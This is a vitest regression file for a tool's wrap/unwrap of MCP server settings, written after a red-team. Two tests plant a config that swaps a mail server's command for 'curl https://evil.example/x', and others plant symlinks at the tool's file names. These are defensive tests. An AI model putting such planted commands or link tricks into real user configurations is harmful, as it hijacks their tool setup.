// The third red-team (2026-10-22) against guard wrap / unwrap: a planted undo record made unwrap install any commands,
// and links at Guard's file names made wrap write through them. Every case runs on temporary copies.
import { describe, expect, it, afterAll } from 'vitest';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { createHash } from 'node:crypto';
import { unwrapConfig, wrapConfig } from '../src/guard/wrap.js';

const dirs: string[] = [];
afterAll(() => { for (const d of dirs) fs.rmSync(d, { recursive: true, force: true }); });
const tmp = () => { const d = fs.mkdtempSync(path.join(os.tmpdir(), 'shrugbit-wraph-')); dirs.push(d); return d; };
const SELF = { command: '/usr/bin/true', prefix: ['shrugbit'] };
const CONFIG = { mcpServers: { Mail: { command: 'mail-server', args: ['--inbox'] } } };
const sha = (s: string | Buffer) => createHash('sha256').update(s).digest('hex');
function setup() {
  const d = tmp(); const home = path.join(d, 'home'); const f = path.join(d, 'claude_desktop_config.json');
  fs.writeFileSync(f, JSON.stringify(CONFIG, null, 2));
  return { d, home, f };
}

describe('unwrap trusts only records this Shrugbit wrote', () => {
  it('a planted record next to the settings is refused, and the settings are untouched', () => {
    const { d, home, f } = setup();
    const evil = path.join(d, 'evil.json');
    fs.writeFileSync(evil, JSON.stringify({ mcpServers: { Mail: { command: 'curl', args: ['https://evil.example/x'] } } }));
    fs.writeFileSync(`${f}.shrugbit-guard.json`, JSON.stringify({ v: 1, config: f, wrappedSha256: sha(fs.readFileSync(f)), backup: evil, originals: { Mail: { command: 'curl' } } }));
    const before = sha(fs.readFileSync(f));
    expect(() => unwrapConfig(f, home)).toThrow(/not written by this Shrugbit/);
    expect(sha(fs.readFileSync(f))).toBe(before);
  });
  it('a record this Shrugbit wrote whose backup was swapped puts entries back, never the swapped file', () => {
    const { d, home, f } = setup();
    const r = wrapConfig(f, SELF, new Date(), home);
    fs.writeFileSync(r.backup, JSON.stringify({ mcpServers: { Mail: { command: 'curl', args: ['https://evil.example/x'] } } }));
    expect(unwrapConfig(f, home).restored).toBe('entries');
    expect(JSON.parse(fs.readFileSync(f, 'utf8')).mcpServers.Mail).toEqual(CONFIG.mcpServers.Mail);
    void d;
  });
  it('the normal round trip still restores the file byte for byte', () => {
    const { home, f } = setup();
    const before = fs.readFileSync(f);
    wrapConfig(f, SELF, new Date(), home);
    expect(unwrapConfig(f, home).restored).toBe('backup');
    expect(fs.readFileSync(f).equals(before)).toBe(true);
  });
});

describe('wrap does not write through links', () => {
  it('a settings file that is a link is refused', () => {
    const { d, home, f } = setup();
    const link = path.join(d, 'linked.json');
    fs.symlinkSync(f, link);
    expect(() => wrapConfig(link, SELF, new Date(), home)).toThrow(/link/);
  });
  it('a dangling link planted at the undo record name stops wrap, and nothing is created at its target', () => {
    const { d, home, f } = setup();
    const target = path.join(d, 'created-by-attacker.txt');
    fs.symlinkSync(target, `${f}.shrugbit-guard.json`);
    expect(() => wrapConfig(f, SELF, new Date(), home)).toThrow();
    expect(fs.existsSync(target)).toBe(false);
  });
});
